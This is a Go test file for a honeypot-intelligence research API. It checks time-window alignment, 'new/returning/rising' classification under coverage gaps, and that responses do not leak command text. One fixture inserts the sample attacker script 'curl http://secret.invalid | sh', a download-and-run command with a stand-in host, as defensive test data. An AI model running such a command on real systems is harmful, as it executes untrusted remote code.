package web

import (
	"context"
	"strings"
	"testing"
	"time"
)

func TestResearchComparisonWindowsAlignAndExcludeFuture(t *testing.T) {
	now := time.Date(2026, 11, 2, 3, 20, 0, 0, time.UTC)
	since, until := now.Add(-24*time.Hour), now
	curS, curU, prS, prU, ok := researchComparisonWindows(since, until, now)
	if !ok {
		t.Fatal("24h selection should produce two complete windows")
	}
	if !curU.Equal(time.Date(2026, 11, 2, 3, 0, 0, 0, time.UTC)) || !prU.Equal(curS) {
		t.Fatalf("windows not aligned/contiguous: current %s..%s prior %s..%s", curS, curU, prS, prU)
	}
	if curU.Sub(curS) != 12*time.Hour || prU.Sub(prS) != 12*time.Hour {
		t.Fatalf("matched windows = %s and %s", curU.Sub(curS), prU.Sub(prS))
	}
	if curU.After(now) {
		t.Fatal("current window extends into the future")
	}
	if _, _, _, _, ok := researchComparisonWindows(now.Add(-30*time.Minute), now, now); ok {
		t.Fatal("a sub-two-hour selection must not be compared")
	}
	futureSince, futureUntil := now.Add(-6*time.Hour), now.Add(3*time.Hour)
	_, curU, _, _, ok = researchComparisonWindows(futureSince, futureUntil, now)
	if !ok || curU.After(now.Truncate(time.Hour)) {
		t.Fatalf("future end was not clamped: ok=%v until=%s", ok, curU)
	}
}

func TestResearchClassifyChangeRequiresCoverage(t *testing.T) {
	currentSince := time.Date(2026, 11, 2, 0, 0, 0, 0, time.UTC)
	priorSince := currentSince.Add(-12 * time.Hour)
	older := priorSince.Add(-48 * time.Hour)
	cases := []struct {
		name                                    string
		cur, prior, curSources, priorSources    int
		first                                   time.Time
		curCovered, priorCovered, distinctive   bool
		curTotal, priorTotal                    int
		wantLabel, wantConfidence, wantBasisSub string
	}{
		{name: "new", cur: 2, curSources: 2, first: currentSince.Add(time.Hour), curCovered: true, priorCovered: true,
			distinctive: true, curTotal: 10, priorTotal: 10, wantLabel: "new within retained history", wantConfidence: "moderate", wantBasisSub: "NOT new globally"},
		{name: "new one source is low", cur: 1, curSources: 1, first: currentSince.Add(time.Hour), curCovered: true, priorCovered: true,
			distinctive: true, curTotal: 10, priorTotal: 10, wantLabel: "new within retained history", wantConfidence: "low", wantBasisSub: "NOT new globally"},
		{name: "returning needs both windows", cur: 2, curSources: 2, first: older, curCovered: true, priorCovered: true,
			distinctive: true, curTotal: 10, priorTotal: 10, wantLabel: "returning after covered quiet", wantConfidence: "moderate", wantBasisSub: "both windows covered"},
		{name: "returning with prior gap is unavailable", cur: 2, curSources: 2, first: older, curCovered: true, priorCovered: false,
			distinctive: true, curTotal: 10, priorTotal: 10, wantLabel: "returning check unavailable (coverage not comparable)", wantConfidence: "low", wantBasisSub: "cannot be read as quiet"},
		{name: "rising prevalence", cur: 4, prior: 1, curSources: 2, priorSources: 1, first: older, curCovered: true, priorCovered: true,
			distinctive: true, curTotal: 10, priorTotal: 10, wantLabel: "rising prevalence", wantConfidence: "moderate", wantBasisSub: "1.5x"},
		{name: "rising with current gap is unavailable", cur: 4, prior: 1, curSources: 2, first: older, curCovered: false, priorCovered: true,
			distinctive: true, curTotal: 10, priorTotal: 10, wantLabel: "prevalence comparison unavailable (coverage not comparable)", wantConfidence: "low", wantBasisSub: "gaps"},
		{name: "steady", cur: 2, prior: 2, curSources: 2, priorSources: 2, first: older, curCovered: true, priorCovered: true,
			distinctive: true, curTotal: 10, priorTotal: 10, wantLabel: "steady", wantConfidence: "low", wantBasisSub: "no prevalence increase"},
		{name: "common-only never becomes a named change", cur: 8, prior: 1, curSources: 4, first: older, curCovered: true, priorCovered: true,
			distinctive: false, curTotal: 10, priorTotal: 10, wantLabel: "rising common behavior (not corroborated)", wantConfidence: "low", wantBasisSub: "not unusual corroboration"},
	}
	rebuild := researchClassifyChange(4, 1, 2, 1, older, currentSince, priorSince, false, true, true, true, 10, 10)
	if rebuild.Label != "comparison unavailable (script rebuild in progress)" || rebuild.Confidence != "low" {
		t.Fatalf("rebuild classification = %+v", rebuild)
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := researchClassifyChange(tc.cur, tc.prior, tc.curSources, tc.priorSources, tc.first,
				currentSince, priorSince, true, tc.curCovered, tc.priorCovered, tc.distinctive, tc.curTotal, tc.priorTotal)
			if got.Label != tc.wantLabel || got.Confidence != tc.wantConfidence || !strings.Contains(got.Basis, tc.wantBasisSub) {
				t.Fatalf("got %+v, want label=%q confidence=%q basis~%q", got, tc.wantLabel, tc.wantConfidence, tc.wantBasisSub)
			}
		})
	}
}

func TestResearchBehaviorHandlerNewAndCoverageGap(t *testing.T) {
	s, mux, _, raw := listTotalsServer(t)
	mux.HandleFunc("/api/intel/research/behavior", s.handleResearchBehavior)
	nowHour := time.Now().UTC().Truncate(time.Hour)
	first := nowHour.Add(-48 * time.Hour).Format("2006-01-02T15:04:05.000000000Z")
	newFirst := nowHour.Add(-time.Hour).Format("2006-01-02T15:04:05.000000000Z")
	current := nowHour.Add(-30 * time.Minute).Format("2006-01-02T15:04:05.000000000Z")
	fpNew := strings.Repeat("a", 64)
	fpReturn := strings.Repeat("b", 64)
	for _, x := range []struct {
		fp, first, session string
	}{{fpNew, newFirst, "new-current"}, {fpReturn, first, "return-current"}} {
		if _, err := raw.Exec(`INSERT INTO scripts(fingerprint,normalized,display,command_count,distinctive,family,family_distance,token_count,first_seen,last_seen)
VALUES(?,?,?,3,1,?,0,3,?,?)`, x.fp, "n", "curl http://secret.invalid | sh", x.fp, x.first, x.first); err != nil {
			t.Fatal(err)
		}
		if _, err := raw.Exec(`INSERT INTO session_scripts(session_id,actor_id,src_ip,line_count,bytes,first_seen,last_seen,updated_at,settled_at,fingerprint)
VALUES(?,?,?,1,10,?,?,?,?,?)`, x.session, "cowrie:"+x.session, "198.51.100.20", current, current, current, current, x.fp); err != nil {
			t.Fatal(err)
		}
	}

	old := researchCoverage
	oldEpoch := researchCoverageEpoch
	defer func() { researchCoverage, researchCoverageEpoch = old, oldEpoch }()
	researchCoverage = func(_ context.Context, _ researchCoverageReader, _, _ time.Time) (bool, error) { return true, nil }
	researchCoverageEpoch = func(_ context.Context, _ researchCoverageReader, _, _ time.Time) (bool, error) { return true, nil }
	var resp researchResponse
	getJSON(t, mux, "/api/intel/research/behavior?window=24", &resp)
	exact := researchFindTable(t, resp, "Exact script behavior")
	row := researchFindRow(t, exact, fpNew)
	if !strings.Contains(row.Cells[0], "new within retained history") {
		t.Fatalf("new row = %+v", row)
	}
	if row.Script != fpNew || row.Session != "new-current" {
		t.Fatalf("new row links = script %q session %q", row.Script, row.Session)
	}
	if strings.Contains(strings.Join(row.Cells, " "), "curl") {
		t.Fatal("response leaked command text")
	}
	returning := researchFindRow(t, exact, fpReturn)
	if !strings.Contains(returning.Cells[0], "returning after covered quiet") {
		t.Fatalf("covered returning row = %+v", returning)
	}

	// The same returning script is claimed only when the prior window is
	// covered; one gap turns the label into an explicit unavailable state.
	researchCoverageEpoch = func(_ context.Context, _ researchCoverageReader, _, _ time.Time) (bool, error) { return false, nil }
	researchCoverage = func(_ context.Context, _ researchCoverageReader, since, _ time.Time) (bool, error) {
		// Handler calls current first, then prior.
		return !since.Before(nowHour.Add(-12 * time.Hour)), nil
	}
	var gap researchResponse
	getJSON(t, mux, "/api/intel/research/behavior?window=24", &gap)
	exact = researchFindTable(t, gap, "Exact script behavior")
	row = researchFindRow(t, exact, fpReturn)
	if !strings.Contains(row.Cells[0], "coverage not comparable") {
		t.Fatalf("gap row = %+v", row)
	}
	if !strings.Contains(gap.Note, "coverage is incomplete") {
		t.Fatalf("gap note = %q", gap.Note)
	}

	// Both halves can be individually covered yet span different epochs; the
	// shared-window check must still suppress a returning claim.
	researchCoverage = func(_ context.Context, _ researchCoverageReader, _, _ time.Time) (bool, error) { return true, nil }
	var epochGap researchResponse
	getJSON(t, mux, "/api/intel/research/behavior?window=24", &epochGap)
	exact = researchFindTable(t, epochGap, "Exact script behavior")
	row = researchFindRow(t, exact, fpReturn)
	if !strings.Contains(row.Cells[0], "coverage not comparable") {
		t.Fatalf("epoch-gap row = %+v", row)
	}
	if !strings.Contains(epochGap.Note, "changes epoch") {
		t.Fatalf("epoch-gap note = %q", epochGap.Note)
	}
}

func researchFindTable(t *testing.T, resp researchResponse, title string) researchTable {
	t.Helper()
	for _, tbl := range resp.Tables {
		if tbl.Title == title {
			return tbl
		}
	}
	t.Fatalf("table %q missing from %+v", title, resp.Tables)
	return researchTable{}
}

func researchFindRow(t *testing.T, tbl researchTable, script string) researchRow {
	t.Helper()
	for _, row := range tbl.Rows {
		if row.Script == script {
			return row
		}
	}
	t.Fatalf("script %q missing from table %q (%+v)", script, tbl.Title, tbl.Rows)
	return researchRow{}
}
